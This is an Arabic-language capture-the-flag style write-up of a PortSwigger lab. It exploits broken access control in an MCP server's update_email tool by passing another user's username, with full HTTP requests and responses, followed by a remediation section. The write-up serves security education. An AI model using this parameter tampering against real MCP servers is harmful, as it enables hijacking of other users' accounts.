# [Broken access control in an MCP server tool](https://portswigger.net/web-security/mcp/lab-broken-access-control-in-an-mcp-tool)

## **`الهدف`**
استخدم سيرفر `MCP` لتغيير البريد الإلكتروني لحساب `Carlos`.
## **`خطوات الحل`**
سنقوم بتسجيل الدخول إلى حساب `wiener:peter` ونقوم بنسخ الـ `API Key`، ثم سنقوم بإرسال طلب تهيئة إلى `/mcp` مع وضع الـ `API Key` الخاص بـ `wiener` في ترويسة `Authorization: Bearer`
```http
POST /mcp HTTP/2
Host: 0aad001c031da53382358891000c0018.web-security-academy.net
Cookie: session=z50CbS3Yih5Dxcaj6OeLafWxQtXTqHDu
Content-Type: application/json
Accept: application/json, text/event-stream
Authorization: Bearer AOjDk8bLZiovgjm9P9BpTGWCNzZ46mIe
Content-Length: 157

{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"repeater","version":"1.0"}}}

```

وسنجد أن الاستجابة تدل على النجاح
```http
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
X-Frame-Options: SAMEORIGIN
Content-Length: 164

{"jsonrpc":"2.0","id":1,"result":{"protocolVersion":"2025-06-18","capabilities":{"tools":{"listChanged":false}},"serverInfo":{"name":"shop-mcp","version":"1.0.0"}}}
```

بعد ذلك سنقوم بتعديل الطلب لعرض الأدوات
```http
POST /mcp HTTP/2
Host: 0aad001c031da53382358891000c0018.web-security-academy.net
Cookie: session=z50CbS3Yih5Dxcaj6OeLafWxQtXTqHDu
Content-Type: application/json
Accept: application/json, text/event-stream
Authorization: Bearer AOjDk8bLZiovgjm9P9BpTGWCNzZ46mIe
Content-Length: 46

{"jsonrpc":"2.0","id":2,"method":"tools/list"}
```

وعن طريق فحص الاستجابة
```http
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
X-Frame-Options: SAMEORIGIN
Content-Length: 1229

{"jsonrpc":"2.0","id":2,"result":{"tools":[{"name":"list_products","title":"List products","description":"Lists the products currently for sale. Optionally filter by category, for example \"Gifts\".","inputSchema":{"type":"object","properties":{"category":{"type":"string","description":"Only return products in this category"}},"required":[],"additionalProperties":false}},{"name":"get_product","title":"Get product","description":"Gets the details of a single product by its ID.","inputSchema":{"type":"object","properties":{"productId":{"type":"string","description":"The product ID"}},"required":["productId"],"additionalProperties":false}},{"name":"get_account_details","title":"Get account details","description":"Gets the username and email address of your account.","inputSchema":{"type":"object","properties":{},"required":[],"additionalProperties":false}},{"name":"update_email","title":"Update email","description":"Updates the email address on your account.","inputSchema":{"type":"object","properties":{"username":{"type":"string","description":"The account to update. Defaults to your account."},"email":{"type":"string","description":"The new email address"}},"required":["email"],"additionalProperties":false}}]}}
```

سنجد أن أداة `update_email` تقبل معامل `username` اختياري بالإضافة إلى معامل إجباري `email`. الجديد، ولذلك سنقوم بإرسال طلب لتغيير بريد `Carlos`
```http
POST /mcp HTTP/2
Host: 0aad001c031da53382358891000c0018.web-security-academy.net
Cookie: session=z50CbS3Yih5Dxcaj6OeLafWxQtXTqHDu
Content-Type: application/json
Accept: application/json, text/event-stream
Authorization: Bearer AOjDk8bLZiovgjm9P9BpTGWCNzZ46mIe
Content-Length: 201

{
  "jsonrpc": "2.0",
  "id": 1,
  "method": "tools/call",
  "params": {
    "name": "update_email",
    "arguments": {
      "username": "carlos",
      "email": "test@test.com"
    }
  }
}
```

وسنجد أن الاستجابة تدل على النجاح لننتهي من حل اللاب.
```http
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
X-Frame-Options: SAMEORIGIN
Content-Length: 113

{"jsonrpc":"2.0","id":1,"result":{"content":[{"type":"text","text":"Email updated for carlos"}],"isError":false}}
```
## **`ترقيع الثغرة`**
يجب أن يعتمد سيرفر `MCP` وتحديدًا أداة `update_email` بشكل أساسي على استخلاص هوية المستخدم المستهدف من سياق المصادقة الموثوق `Authentication Context` المرتبط بالـ `API Key` المُرسل في ترويسة `Authorization` على مستوى السيرفر `Server-Side`، وعدم الاعتماد نهائياً على أي معرف مستخدم `username` يُرسله العميل داخل معاملات الطلب `arguments`، وذلك لمنع ثغرات التلاعب بالصلاحيات الأفقية `IDOR / BOLA`.

ويجب تقليص سطح الهجوم عبر إزالة المعامل الاختياري `username` بالكامل من الـ `inputSchema` الخاصة بأداة `update_email` طالما أن الغرض المعلن للأداة هو تحديث بريد المستخدم الخاص به فقط، مع الإبقاء على تفعيل `additionalProperties: false` وفرض التحقق الصارم من المخطط `Strict Schema Validation` على مستوى السيرفر لرفض أي معاملات إضافية غير مصرح بها.

وفي حال وجود حاجة عمل فعلية تتيح للموظفين أو المسؤولين تعديل البريد الإلكتروني لحسابات عملاء آخرين، يجب فصل هذه الوظيفة في أداة إدارية مستقلة تماماً (مثل `admin_update_email`) مقيدة بصلاحيات الأدوار `RBAC`، أو تطبيق تحقق صارم من ملكية الكائن `Object-Level Authorization` داخل معالج الأداة بحيث لا يُسمح بالتعديل إلا إذا تطابق `username` المستهدف مع صاحب الـ `API Key` أو كان المستخدم يمتلك صلاحية إدارية صريحة.

ويجب تطبيق مبدأ أقل صلاحية `Least Privilege` عند تواصل سيرفر `MCP` مع الـ `Backend` أو قاعدة البيانات، وذلك عبر تمرير هوية المستخدم الفعلية أو رمز مقيد الصلاحيات `Scoped Token` بدلًا من تنفيذ التعديل باستخدام حساب خدمة عام بصلاحيات واسعة `Privileged Service Account`، مما يضمن رفض الـ `Backend` لتعديل بيانات مستخدم آخر كطبقة حماية إضافية حتى لو حدث خلل في منطق أداة الـ `MCP`.

ويجب التحقق من صحة قيمة المعامل `email` على مستوى السيرفر وتقييدها بصيغة بريد إلكتروني صحيحة داخل الـ `inputSchema`، مع تطبيق خطوات أمان إضافية للعمليات الحساسة مثل إرسال رابط تأكيد `Email Verification` قبل اعتماد التغيير الفعلي، بالإضافة إلى تفعيل التسجيل والمراقبة الأمنية `Security Logging & Monitoring` لرصد أي محاولات لتمرير معاملات غير مصرح بها أو استهداف حسابات مستخدمين آخرين.
